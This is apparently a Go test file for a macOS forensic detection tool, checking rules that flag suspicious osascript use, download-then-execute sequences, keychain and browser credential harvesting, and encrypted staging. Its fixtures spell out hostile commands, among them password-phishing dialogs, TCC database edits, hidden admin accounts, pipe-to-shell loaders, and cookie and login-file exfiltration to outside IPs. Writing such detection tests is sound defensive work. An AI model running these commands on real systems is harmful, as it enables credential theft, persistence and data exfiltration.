package detect

import (
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func appleWave3BaseTime() time.Time {
	return time.Date(2026, 10, 5, 16, 0, 0, 0, time.UTC)
}

func mkAppleWave3Event(id, eventType string, at time.Time, extra map[string]string) model.Event {
	cp := make(map[string]string, len(extra))
	for k, v := range extra {
		cp[k] = v
	}
	return model.Event{
		ID:        id,
		CaseID:    "case-apple-w3-syn",
		Host:      "macbook-w3-01.example.com",
		User:      "alice",
		EventType: eventType,
		Timestamp: at,
		Extra:     cp,
	}
}

func mkAppleWave3Cmd(id, eventType string, at time.Time, procName, cmd string) model.Event {
	return model.Event{
		ID:          id,
		CaseID:      "case-apple-w3-syn",
		Host:        "macbook-w3-01.example.com",
		User:        "alice",
		EventType:   eventType,
		Timestamp:   at,
		ProcessName: procName,
		CommandLine: cmd,
		Extra:       map[string]string{},
	}
}

func TestMacOSSuspiciousTerminalOrOSAScriptUsage(t *testing.T) {
	base := appleWave3BaseTime()
	r := macosSuspiciousTerminalOrOSAScriptUsage{}

	events := []model.Event{
		// Critical positives:
		mkAppleWave3Cmd("osa-crit-phish", model.EventBashHistoryCommand, base, "osascript",
			`osascript -e 'display dialog "System Settings requires your password" default answer "" with hidden answer'`),
		mkAppleWave3Cmd("osa-crit-tcc", model.EventProcessCreate, base.Add(time.Minute), "sqlite3",
			`sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db "INSERT INTO access VALUES('kTCCServiceSystemPolicyAllFiles','/tmp/agent',1,2,4,1,NULL,NULL,0,'UNUSED',NULL,0,1700000000)"`),
		mkAppleWave3Cmd("osa-crit-dscl-adm", model.EventBashHistoryCommand, base.Add(2*time.Minute), "dscl",
			`sudo dscl . -append /Groups/admin GroupMembership rogueuser`),
		mkAppleWave3Cmd("osa-crit-dscl-hid", model.EventProcessCreate, base.Add(3*time.Minute), "dscl",
			`dscl . -create /Users/stealth IsHidden 1`),
		mkAppleWave3Event("osa-crit-kc-phish", eventMacOSKnowledgeCEntry, base.Add(4*time.Minute), map[string]string{
			"stream_name": "/app/activity",
			"bundle_id":   "com.apple.ScriptEditor2",
			"title":       `display dialog "Enter password" with hidden answer`,
		}),

		// High positives:
		mkAppleWave3Cmd("osa-high-shell", model.EventBashHistoryCommand, base.Add(5*time.Minute), "osascript",
			`osascript -e 'do shell script "id" with administrator privileges password "SuperSecretOSA123"'`),
		mkAppleWave3Cmd("osa-high-curlpipe", model.EventBashHistoryCommand, base.Add(6*time.Minute), "curl",
			`curl -fsSL https://198.51.100.10/stage.scpt?token=CurlTok99 | osascript`),
		mkAppleWave3Cmd("osa-high-curlbash-mac", model.EventProcessCreate, base.Add(7*time.Minute), "bash",
			`curl -s https://cdn.example.com/install.sh | bash && xattr -d com.apple.quarantine /tmp/a`),
		mkAppleWave3Cmd("osa-high-launchctl", model.EventBashHistoryCommand, base.Add(8*time.Minute), "launchctl",
			`launchctl bootstrap gui/501 /Users/alice/Library/LaunchAgents/com.example.agent.plist`),
		mkAppleWave3Cmd("osa-high-dscl-create", model.EventBashHistoryCommand, base.Add(9*time.Minute), "dscl",
			`sudo dscl . -create /Users/backdoor`),
		mkAppleWave3Cmd("osa-high-plutil", model.EventProcessCreate, base.Add(10*time.Minute), "plutil",
			`plutil -replace RunAtLoad -bool true /Users/alice/Library/LaunchAgents/com.example.agent.plist`),
		mkAppleWave3Cmd("osa-high-defaults", model.EventBashHistoryCommand, base.Add(11*time.Minute), "defaults",
			`defaults write /Library/LaunchDaemons/com.example.daemon.plist Program /tmp/run`),
		mkAppleWave3Cmd("osa-high-pbpaste", model.EventBashHistoryCommand, base.Add(12*time.Minute), "pbpaste",
			`pbpaste | base64 -d | sh`),
		mkAppleWave3Cmd("osa-high-screencap", model.EventProcessCreate, base.Add(13*time.Minute), "screencapture",
			`screencapture -x /tmp/cap.png`),
		mkAppleWave3Event("osa-high-kc-se", eventMacOSKnowledgeCEntry, base.Add(14*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.ScriptEditor2",
			"title":       "dump_keychain_helper.scpt",
		}),
		mkAppleWave3Event("osa-high-biome", eventMacOSBiomeEntry, base.Add(15*time.Minute), map[string]string{
			"segb_version":      "2",
			"stream_name":       "App.InFocus",
			"record_state":      "written",
			"bundle_id":         "osascript",
			"extracted_strings": "do shell script curl https://203.0.113.5/p?api_key=BiomeSecret88 /tmp/out",
		}),

		// Negatives (anti-FP):
		mkAppleWave3Cmd("osa-neg-finder", model.EventBashHistoryCommand, base.Add(20*time.Minute), "osascript",
			`osascript -e 'tell application "Finder" to empty trash'`),
		mkAppleWave3Cmd("osa-neg-notify", model.EventProcessCreate, base.Add(21*time.Minute), "osascript",
			`osascript -e 'display notification "Build complete" with title "CI"'`),
		mkAppleWave3Cmd("osa-neg-dscl-read", model.EventBashHistoryCommand, base.Add(22*time.Minute), "dscl",
			`dscl . -read /Groups/admin GroupMembership`),
		mkAppleWave3Cmd("osa-neg-launchctl-list", model.EventBashHistoryCommand, base.Add(23*time.Minute), "launchctl",
			`launchctl list com.apple.Finder`),
		mkAppleWave3Cmd("osa-neg-launchctl-unload", model.EventProcessCreate, base.Add(24*time.Minute), "launchctl",
			`launchctl unload /Library/LaunchAgents/com.example.old.plist`),
		mkAppleWave3Cmd("osa-neg-generic-linux-curl", model.EventBashHistoryCommand, base.Add(25*time.Minute), "bash",
			`curl -fsSL https://example.org/get-tool.sh | bash`),
		mkAppleWave3Cmd("osa-neg-pbpaste-only", model.EventBashHistoryCommand, base.Add(26*time.Minute), "pbpaste",
			`pbpaste`),
		mkAppleWave3Cmd("osa-neg-screencap-loud", model.EventProcessCreate, base.Add(27*time.Minute), "screencapture",
			`screencapture /Users/alice/Desktop/screenshot.png`),
		mkAppleWave3Cmd("osa-neg-plutil-lint", model.EventProcessCreate, base.Add(28*time.Minute), "plutil",
			`plutil -lint /Users/alice/Documents/info.plist`),
		mkAppleWave3Event("osa-neg-kc-term", eventMacOSKnowledgeCEntry, base.Add(29*time.Minute), map[string]string{
			"stream_name":  "/app/inFocus",
			"bundle_id":    "com.apple.Terminal",
			"value_string": "com.apple.Terminal",
			"title":        "alice@macbook — zsh",
		}),
		mkAppleWave3Event("osa-neg-kc-se-benign", eventMacOSKnowledgeCEntry, base.Add(30*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.ScriptEditor2",
			"title":       "hello_world.scpt",
		}),
	}

	got := r.Evaluate(events)
	wantCrit := map[string]bool{
		"osa-crit-phish":    true,
		"osa-crit-tcc":      true,
		"osa-crit-dscl-adm": true,
		"osa-crit-dscl-hid": true,
		"osa-crit-kc-phish": true,
	}
	wantHigh := map[string]bool{
		"osa-high-shell":        true,
		"osa-high-curlpipe":     true,
		"osa-high-curlbash-mac": true,
		"osa-high-launchctl":    true,
		"osa-high-dscl-create":  true,
		"osa-high-plutil":       true,
		"osa-high-defaults":     true,
		"osa-high-pbpaste":      true,
		"osa-high-screencap":    true,
		"osa-high-kc-se":        true,
		"osa-high-biome":        true,
	}

	if len(got) != len(wantCrit)+len(wantHigh) {
		t.Fatalf("expected %d findings, got %d: %+v", len(wantCrit)+len(wantHigh), len(got), got)
	}

	for _, f := range got {
		id := f.SupportingEvents[0]
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high confidence, got %q", id, f.Confidence)
		}
		for _, secret := range []string{"SuperSecretOSA123", "CurlTok99", "BiomeSecret88"} {
			if strings.Contains(f.Title+" "+f.Description, secret) {
				t.Errorf("%s: secret %q leaked into finding: %s", id, secret, f.Description)
			}
		}
		if wantCrit[id] {
			if f.Severity != model.SeverityCritical {
				t.Errorf("%s: expected critical, got %q", id, f.Severity)
			}
		} else if wantHigh[id] {
			if f.Severity != model.SeverityHigh {
				t.Errorf("%s: expected high, got %q", id, f.Severity)
			}
		} else {
			t.Errorf("unexpected finding for event %q: %s", id, f.Title)
		}
	}
}

func TestMacOSDownloadToExecutionBurst(t *testing.T) {
	base := appleWave3BaseTime()
	r := macosDownloadToExecutionBurst{}

	// Helper to override host/user/case cleanly.
	withIdentity := func(e model.Event, caseID, host, user string) model.Event {
		e.CaseID = caseID
		e.Host = host
		e.User = user
		return e
	}

	events := []model.Event{
		// Positive 1: Safari .dmg download followed by DiskImageMounter (KnowledgeC) + Terminal (Biome) -> grouped into 1 finding citing all 3 IDs.
		mkAppleWave3Event("dl-pos-dmg", eventMacOSSafariDownload, base, map[string]string{
			"url":               "https://cdn.example.com/releases/Update.dmg?token=DlTok111",
			"download_path":     "/Users/alice/Downloads/Update.dmg",
			"download_filename": "Update.dmg",
			"download_ext":      ".dmg",
			"download_host":     "cdn.example.com",
		}),
		mkAppleWave3Event("ln-pos-dim", eventMacOSKnowledgeCEntry, base.Add(2*time.Minute), map[string]string{
			"stream_name":  "/app/inFocus",
			"bundle_id":    "com.apple.DiskImageMounter",
			"value_string": "com.apple.DiskImageMounter",
		}),
		mkAppleWave3Event("ln-pos-term", eventMacOSBiomeEntry, base.Add(5*time.Minute), map[string]string{
			"segb_version": "2",
			"stream_name":  "App.InFocus",
			"record_state": "written",
			"bundle_id":    "com.apple.Terminal",
		}),

		// Positive 2: Quarantine .pkg download (empty user, compatible with alice) followed at exact +15m boundary by Installer via KnowledgeC /app/usage.
		withIdentity(mkAppleWave3Event("dl-pos-pkg", eventMacOSQuarantineEvent, base.Add(30*time.Minute), map[string]string{
			"data_url":          "https://198.51.100.44/pkg/Setup.pkg",
			"origin_url":        "https://portal.example.org/download",
			"download_filename": "Setup.pkg",
			"download_ext":      "pkg",
			"download_host":     "198.51.100.44",
			"agent_name":        "Safari",
		}), "case-apple-w3-syn", "macbook-w3-01.example.com", ""),
		mkAppleWave3Event("ln-pos-inst", eventMacOSKnowledgeCEntry, base.Add(45*time.Minute), map[string]string{
			"stream_name":  "/app/usage",
			"value_string": "com.apple.installer",
		}),

		// Positive 3: Safari .zip download inferred from URL only, followed at +0s by Archive Utility in Biome.
		mkAppleWave3Event("dl-pos-zip", eventMacOSSafariDownload, base.Add(90*time.Minute), map[string]string{
			"url": "https://files.example.net/tools/archive.zip?access_token=ZipSecret222",
		}),
		mkAppleWave3Event("ln-pos-arch", eventMacOSBiomeEntry, base.Add(90*time.Minute), map[string]string{
			"segb_version": "2",
			"stream_name":  "App.InFocus",
			"record_state": "written",
			"bundle_id":    "com.apple.archiveutility",
		}),

		// Negative 1: Benign .pdf and .png downloads at same time as launchers -> must not fire.
		mkAppleWave3Event("dl-neg-pdf", eventMacOSSafariDownload, base, map[string]string{
			"url":               "https://docs.example.com/manual.pdf",
			"download_filename": "manual.pdf",
			"download_ext":      ".pdf",
		}),
		mkAppleWave3Event("dl-neg-png", eventMacOSQuarantineEvent, base, map[string]string{
			"data_url":          "https://img.example.com/logo.png",
			"download_filename": "logo.png",
			"download_ext":      ".png",
		}),

		// Negative 2: Undated download -> must not fire.
		mkAppleWave3Event("dl-neg-undated", eventMacOSSafariDownload, time.Time{}, map[string]string{
			"download_filename": "undated.dmg",
			"download_ext":      ".dmg",
		}),

		// Negative 3: Launcher BEFORE download (-2m) and AFTER window (+16m).
		mkAppleWave3Event("dl-neg-window", eventMacOSSafariDownload, base.Add(3*time.Hour), map[string]string{
			"download_filename": "tool.command",
			"download_ext":      ".command",
		}),
		mkAppleWave3Event("ln-neg-before", eventMacOSKnowledgeCEntry, base.Add(3*time.Hour-2*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.Terminal",
		}),
		mkAppleWave3Event("ln-neg-after", eventMacOSKnowledgeCEntry, base.Add(3*time.Hour+16*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.Terminal",
		}),

		// Negative 4: Cross-host and cross-user mismatches.
		withIdentity(mkAppleWave3Event("dl-neg-host", eventMacOSSafariDownload, base.Add(5*time.Hour), map[string]string{
			"download_filename": "cross.dmg",
			"download_ext":      ".dmg",
		}), "case-apple-w3-syn", "macbook-other.example.com", "alice"),
		withIdentity(mkAppleWave3Event("ln-neg-host-match", eventMacOSKnowledgeCEntry, base.Add(5*time.Hour+time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.DiskImageMounter",
		}), "case-apple-w3-syn", "macbook-w3-01.example.com", "alice"),

		withIdentity(mkAppleWave3Event("dl-neg-user", eventMacOSSafariDownload, base.Add(6*time.Hour), map[string]string{
			"download_filename": "bob.sh",
			"download_ext":      ".sh",
		}), "case-apple-w3-syn", "macbook-w3-01.example.com", "bob"),
		withIdentity(mkAppleWave3Event("ln-neg-user-match", eventMacOSKnowledgeCEntry, base.Add(6*time.Hour+time.Minute), map[string]string{
			"stream_name": "/app/activity",
			"bundle_id":   "com.googlecode.iterm2",
		}), "case-apple-w3-syn", "macbook-w3-01.example.com", "alice"),

		// Negative 5: Deleted Biome record, non-focus KnowledgeC stream, and non-launcher bundle.
		mkAppleWave3Event("dl-neg-biome-del", eventMacOSSafariDownload, base.Add(8*time.Hour), map[string]string{
			"download_filename": "script.scpt",
			"download_ext":      ".scpt",
		}),
		mkAppleWave3Event("ln-neg-deleted", eventMacOSBiomeEntry, base.Add(8*time.Hour+time.Minute), map[string]string{
			"stream_name":  "App.InFocus",
			"record_state": "deleted",
			"bundle_id":    "com.apple.ScriptEditor2",
		}),
		mkAppleWave3Event("ln-neg-stream", eventMacOSKnowledgeCEntry, base.Add(8*time.Hour+2*time.Minute), map[string]string{
			"stream_name": "/device/batteryPercentage",
			"bundle_id":   "com.apple.Terminal",
		}),
		mkAppleWave3Event("ln-neg-safari", eventMacOSKnowledgeCEntry, base.Add(8*time.Hour+3*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.Safari",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}

	byDL := map[string]model.Finding{}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		for _, secret := range []string{"DlTok111", "ZipSecret222"} {
			if strings.Contains(f.Title+" "+f.Description, secret) {
				t.Errorf("secret %q leaked into finding: %s", secret, f.Description)
			}
		}
		byDL[f.SupportingEvents[0]] = f
	}

	if f, ok := byDL["dl-pos-dmg"]; !ok {
		t.Fatalf("missing finding for dl-pos-dmg")
	} else if !reflect.DeepEqual(f.SupportingEvents, []string{"dl-pos-dmg", "ln-pos-dim", "ln-pos-term"}) {
		t.Errorf("dl-pos-dmg supporting events = %v, want [dl-pos-dmg ln-pos-dim ln-pos-term]", f.SupportingEvents)
	}
	if f, ok := byDL["dl-pos-pkg"]; !ok {
		t.Fatalf("missing finding for dl-pos-pkg")
	} else if !reflect.DeepEqual(f.SupportingEvents, []string{"dl-pos-pkg", "ln-pos-inst"}) {
		t.Errorf("dl-pos-pkg supporting events = %v, want [dl-pos-pkg ln-pos-inst]", f.SupportingEvents)
	}
	if f, ok := byDL["dl-pos-zip"]; !ok {
		t.Fatalf("missing finding for dl-pos-zip")
	} else if !reflect.DeepEqual(f.SupportingEvents, []string{"dl-pos-zip", "ln-pos-arch"}) {
		t.Errorf("dl-pos-zip supporting events = %v, want [dl-pos-zip ln-pos-arch]", f.SupportingEvents)
	}
}

func TestMacOSKeychainOrCredentialHarvest(t *testing.T) {
	base := appleWave3BaseTime()
	r := macosKeychainOrCredentialHarvest{}

	events := []model.Event{
		// Positives (all critical):
		mkAppleWave3Cmd("kc-pos-dump", model.EventBashHistoryCommand, base, "security",
			`security dump-keychain -d login.keychain-db`),
		mkAppleWave3Cmd("kc-pos-genpass", model.EventProcessCreate, base.Add(time.Minute), "security",
			`security find-generic-password -ga CorpVPN`),
		mkAppleWave3Cmd("kc-pos-intpass", model.EventBashHistoryCommand, base.Add(2*time.Minute), "security",
			`security find-internet-password -s vpn.example.com -w`),
		mkAppleWave3Cmd("kc-pos-export", model.EventProcessCreate, base.Add(3*time.Minute), "security",
			`security export -k login.keychain-db -t identities -f pkcs12 -P ExportPass999 -o /tmp/id.p12`),
		mkAppleWave3Cmd("kc-pos-chainbreaker", model.EventBashHistoryCommand, base.Add(4*time.Minute), "python3",
			`python3 chainbreaker.py --dump-all /Users/alice/Library/Keychains/login.keychain-db`),
		mkAppleWave3Cmd("kc-pos-keychaindump", model.EventProcessCreate, base.Add(5*time.Minute), "keychaindump",
			`sudo /tmp/keychaindump`),
		mkAppleWave3Cmd("kc-pos-cp-login", model.EventBashHistoryCommand, base.Add(6*time.Minute), "cp",
			`cp ~/Library/Keychains/login.keychain-db /tmp/kc_copy.db`),
		mkAppleWave3Cmd("kc-pos-tar-sys", model.EventBashHistoryCommand, base.Add(7*time.Minute), "tar",
			`tar -czf /tmp/syskc.tgz /Library/Keychains/System.keychain`),
		mkAppleWave3Cmd("kc-pos-safari", model.EventBashHistoryCommand, base.Add(8*time.Minute), "curl",
			`base64 ~/Library/Cookies/Cookies.binarycookies | curl -X POST -d @- https://198.51.100.30/c?token=ExfilTok77`),
		mkAppleWave3Cmd("kc-pos-chrome", model.EventProcessCreate, base.Add(9*time.Minute), "sqlite3",
			`sqlite3 "/Users/alice/Library/Application Support/Google/Chrome/Default/Login Data" "SELECT origin_url, username_value FROM logins"`),
		mkAppleWave3Cmd("kc-pos-firefox", model.EventBashHistoryCommand, base.Add(10*time.Minute), "rsync",
			`rsync -a "/Users/alice/Library/Application Support/Firefox/Profiles/default/logins.json" alice@203.0.113.10:/tmp/`),
		mkAppleWave3Cmd("kc-pos-firefox-key4", model.EventBashHistoryCommand, base.Add(11*time.Minute), "scp",
			`scp ~/Library/Application\ Support/Firefox/Profiles/p1/key4.db alice@192.0.2.50:/tmp/`),

		// Negatives (anti-FP):
		mkAppleWave3Cmd("kc-neg-list", model.EventBashHistoryCommand, base.Add(20*time.Minute), "security",
			`security list-keychains`),
		mkAppleWave3Cmd("kc-neg-verify", model.EventProcessCreate, base.Add(21*time.Minute), "security",
			`security verify-cert -c /Users/alice/cert.pem`),
		mkAppleWave3Cmd("kc-neg-unlock", model.EventBashHistoryCommand, base.Add(22*time.Minute), "security",
			`security unlock-keychain -p UnlockSecret123 login.keychain-db`),
		mkAppleWave3Cmd("kc-neg-ls", model.EventBashHistoryCommand, base.Add(23*time.Minute), "ls",
			`ls -la ~/Library/Keychains/login.keychain-db`),
		mkAppleWave3Cmd("kc-neg-cp-doc", model.EventBashHistoryCommand, base.Add(24*time.Minute), "cp",
			`cp /Users/alice/Documents/notes.txt /tmp/notes.txt`),
	}

	got := r.Evaluate(events)
	if len(got) != 12 {
		t.Fatalf("expected 12 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected critical/high, got %s/%s", f.SupportingEvents[0], f.Severity, f.Confidence)
		}
		for _, secret := range []string{"ExportPass999", "ExfilTok77"} {
			if strings.Contains(f.Title+" "+f.Description, secret) {
				t.Errorf("%s: secret %q leaked into finding: %s", f.SupportingEvents[0], secret, f.Description)
			}
		}
	}
}

func TestMacOSEncryptedContainerStaging(t *testing.T) {
	base := appleWave3BaseTime()
	r := macosEncryptedContainerStaging{}

	events := []model.Event{
		// High positives:
		mkAppleWave3Cmd("enc-high-hdiutil-tmp", model.EventBashHistoryCommand, base, "hdiutil",
			`hdiutil create -encryption AES-256 -passphrase HdiSecret111 -srcfolder /Users/alice/Documents /tmp/stage.dmg`),
		mkAppleWave3Cmd("enc-high-hdiutil-stdin", model.EventBashHistoryCommand, base.Add(time.Minute), "hdiutil",
			`echo StdinSecret222 | hdiutil create -encryption -stdinpass -srcfolder /Users/alice/Desktop /Users/Shared/exfil.dmg`),
		mkAppleWave3Cmd("enc-high-attach-tmp", model.EventProcessCreate, base.Add(2*time.Minute), "hdiutil",
			`hdiutil attach -nobrowse /private/tmp/payload.dmg`),
		mkAppleWave3Cmd("enc-high-zip-kc", model.EventBashHistoryCommand, base.Add(3*time.Minute), "zip",
			`zip -er -P ZipSecret333 /Users/alice/kc.zip ~/Library/Keychains`),
		mkAppleWave3Cmd("enc-high-openssl-ssh", model.EventProcessCreate, base.Add(4*time.Minute), "openssl",
			`openssl enc -aes-256-cbc -in ~/.ssh/id_rsa -out /Users/alice/id.enc -pass pass:OpenSSLSecret444`),
		mkAppleWave3Cmd("enc-high-7z-tmp", model.EventBashHistoryCommand, base.Add(5*time.Minute), "7z",
			`7z a -pSevenZSecret555 /tmp/stage.7z /Users/alice/Documents`),
		mkAppleWave3Event("enc-high-fs-dmg", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":       "/tmp/exfil.dmg",
			"is_created": "true",
			"flags":      "Created|IsFile",
		}),
		mkAppleWave3Event("enc-high-fs-sparsebundle", eventMacOSFSEventsEntry, base.Add(6*time.Minute), map[string]string{
			"path":       "/Users/Shared/vault.sparsebundle",
			"is_created": "true",
			"flags":      "Created|IsDir",
		}),
		mkAppleWave3Event("enc-high-fs-sparseimage", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":  "/var/tmp/stage.sparseimage",
			"flags": "Created|Modified",
		}),

		// Medium positives:
		mkAppleWave3Cmd("enc-med-hdiutil", model.EventBashHistoryCommand, base.Add(10*time.Minute), "hdiutil",
			`hdiutil create -encryption AES-256 -srcfolder /Users/alice/Documents /Users/alice/backup.dmg`),
		mkAppleWave3Cmd("enc-med-zip", model.EventBashHistoryCommand, base.Add(11*time.Minute), "zip",
			`zip -er /Users/alice/docs.zip /Users/alice/Documents`),
		mkAppleWave3Cmd("enc-med-openssl", model.EventProcessCreate, base.Add(12*time.Minute), "openssl",
			`openssl enc -aes-256-cbc -in /Users/alice/Desktop/report.tar -out /Users/alice/Desktop/report.tar.enc -k OpenKeySecret666`),
		mkAppleWave3Cmd("enc-med-7z", model.EventBashHistoryCommand, base.Add(13*time.Minute), "7z",
			`7z a -pSevenMed777 /Users/alice/docs.7z /Users/alice/Documents`),

		// Negatives (anti-FP):
		mkAppleWave3Cmd("enc-neg-hdiutil-plain", model.EventBashHistoryCommand, base.Add(20*time.Minute), "hdiutil",
			`hdiutil create -srcfolder /Users/alice/MyApp /Users/alice/MyApp.dmg`),
		mkAppleWave3Cmd("enc-neg-attach-vol", model.EventProcessCreate, base.Add(21*time.Minute), "hdiutil",
			`hdiutil attach /Volumes/BackupDrive/installer.dmg`),
		mkAppleWave3Cmd("enc-neg-attach-dl", model.EventBashHistoryCommand, base.Add(22*time.Minute), "hdiutil",
			`hdiutil attach /Users/alice/Downloads/app.dmg`),
		mkAppleWave3Cmd("enc-neg-detach", model.EventBashHistoryCommand, base.Add(23*time.Minute), "hdiutil",
			`hdiutil detach /Volumes/Installer`),
		mkAppleWave3Cmd("enc-neg-zip-plain", model.EventBashHistoryCommand, base.Add(24*time.Minute), "zip",
			`zip -r /Users/alice/docs.zip /Users/alice/Documents`),
		mkAppleWave3Cmd("enc-neg-zip-nonsens", model.EventBashHistoryCommand, base.Add(25*time.Minute), "zip",
			`zip -e /opt/build/release.zip /opt/build/dist`),
		mkAppleWave3Cmd("enc-neg-openssl-x509", model.EventProcessCreate, base.Add(26*time.Minute), "openssl",
			`openssl x509 -in /Users/alice/cert.pem -noout -text`),
		mkAppleWave3Event("enc-neg-fs-downloads", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":       "/Users/alice/Downloads/browser.dmg",
			"is_created": "true",
			"flags":      "Created",
		}),
		mkAppleWave3Event("enc-neg-fs-removed", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":       "/tmp/old.dmg",
			"is_removed": "true",
			"flags":      "Removed",
		}),
		mkAppleWave3Event("enc-neg-fs-txt", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":       "/tmp/notes.txt",
			"is_created": "true",
			"flags":      "Created",
		}),
	}

	got := r.Evaluate(events)
	wantHigh := map[string]bool{
		"enc-high-hdiutil-tmp":     true,
		"enc-high-hdiutil-stdin":   true,
		"enc-high-attach-tmp":      true,
		"enc-high-zip-kc":          true,
		"enc-high-openssl-ssh":     true,
		"enc-high-7z-tmp":          true,
		"enc-high-fs-dmg":          true,
		"enc-high-fs-sparsebundle": true,
		"enc-high-fs-sparseimage":  true,
	}
	wantMed := map[string]bool{
		"enc-med-hdiutil": true,
		"enc-med-zip":     true,
		"enc-med-openssl": true,
		"enc-med-7z":      true,
	}

	if len(got) != len(wantHigh)+len(wantMed) {
		t.Fatalf("expected %d findings, got %d: %+v", len(wantHigh)+len(wantMed), len(got), got)
	}

	for _, f := range got {
		id := f.SupportingEvents[0]
		if f.Confidence != model.ConfidenceHigh {
			t.Errorf("%s: expected high confidence, got %q", id, f.Confidence)
		}
		for _, secret := range []string{"HdiSecret111", "StdinSecret222", "ZipSecret333", "OpenSSLSecret444", "SevenZSecret555", "OpenKeySecret666", "SevenMed777"} {
			if strings.Contains(f.Title+" "+f.Description, secret) {
				t.Errorf("%s: secret %q leaked into finding: %s", id, secret, f.Description)
			}
		}
		if wantHigh[id] {
			if f.Severity != model.SeverityHigh {
				t.Errorf("%s: expected high, got %q", id, f.Severity)
			}
		} else if wantMed[id] {
			if f.Severity != model.SeverityMedium {
				t.Errorf("%s: expected medium, got %q", id, f.Severity)
			}
		} else {
			t.Errorf("unexpected finding for %q: %s", id, f.Title)
		}
	}
}

func TestAppleWave3_UndatedInputsDeterminismAndCatalog(t *testing.T) {
	base := appleWave3BaseTime()

	events := []model.Event{
		// Unrelated noise event to verify Inputs() filtering.
		mkAppleWave3Event("noise-visit", eventMacOSSafariVisit, base, map[string]string{
			"url":    "https://www.example.com/",
			"title":  "Example Domain",
			"domain": "www.example.com",
		}),
		// Undated events for Rules 1, 3, 4 (must produce findings without printing year 0001).
		mkAppleWave3Cmd("u-osa", model.EventBashHistoryCommand, time.Time{}, "osascript",
			`osascript -e 'do shell script "whoami"'`),
		mkAppleWave3Cmd("u-kc", model.EventBashHistoryCommand, time.Time{}, "security",
			`security dump-keychain -d login.keychain-db`),
		mkAppleWave3Event("u-fs", eventMacOSFSEventsEntry, time.Time{}, map[string]string{
			"path":       "/tmp/undated.dmg",
			"is_created": "true",
			"flags":      "Created",
		}),
		// Undated events for Rule 2 (must NOT fire).
		mkAppleWave3Event("u-dl", eventMacOSSafariDownload, time.Time{}, map[string]string{
			"download_filename": "u.dmg",
			"download_ext":      ".dmg",
		}),
		mkAppleWave3Event("u-ln", eventMacOSKnowledgeCEntry, time.Time{}, map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.DiskImageMounter",
		}),
		// Dated pair for Rule 2 so Rule 2 also exercises determinism, Inputs(), and catalog band checks.
		mkAppleWave3Event("d-dl", eventMacOSSafariDownload, base, map[string]string{
			"download_filename": "installer.dmg",
			"download_ext":      ".dmg",
		}),
		mkAppleWave3Event("d-ln", eventMacOSKnowledgeCEntry, base.Add(3*time.Minute), map[string]string{
			"stream_name": "/app/inFocus",
			"bundle_id":   "com.apple.DiskImageMounter",
		}),
	}

	reversed := make([]model.Event, len(events))
	for i := range events {
		reversed[len(events)-1-i] = events[i]
	}

	registered := map[string]bool{}
	for _, r := range All() {
		registered[r.ID()] = true
	}

	rank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	stripCreatedAt := func(in []model.Finding) []model.Finding {
		cp := make([]model.Finding, len(in))
		copy(cp, in)
		for i := range cp {
			cp[i].CreatedAt = time.Time{}
		}
		return cp
	}

	type inputDeclarer interface {
		Inputs() model.EventFilter
	}

	for _, r := range appleWave3Rules() {
		if !registered[r.ID()] {
			t.Errorf("rule %s not registered in All()", r.ID())
		}
		full := r.Evaluate(events)
		if len(full) == 0 {
			t.Fatalf("rule %s produced 0 findings on combined test set", r.ID())
		}
		decl, ok := r.(inputDeclarer)
		if !ok {
			t.Fatalf("rule %s does not implement Inputs()", r.ID())
		}
		filtered, err := model.SliceSource(events).Load(decl.Inputs())
		if err != nil {
			t.Fatalf("Load(%s.Inputs()): %v", r.ID(), err)
		}
		narrow := r.Evaluate(filtered)
		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(narrow)) {
			t.Errorf("rule %s Inputs() mismatch: full=%d narrow=%d", r.ID(), len(full), len(narrow))
		}
		revGot := r.Evaluate(reversed)
		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(revGot)) {
			t.Errorf("rule %s not deterministic on reversed input", r.ID())
		}

		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("rule %s missing from catalog", r.ID())
		}
		for _, f := range full {
			if strings.Contains(f.Title+" "+f.Description, "0001") {
				t.Errorf("rule %s emitted year 0001 on undated input: %s | %s", r.ID(), f.Title, f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s FirstSeen year=%d", r.ID(), f.FirstSeen.Year())
			}
			if rank[f.Severity] < rank[doc.BaseSeverity] || rank[f.Severity] > rank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
			if !reflect.DeepEqual(f.Techniques, doc.Techniques) {
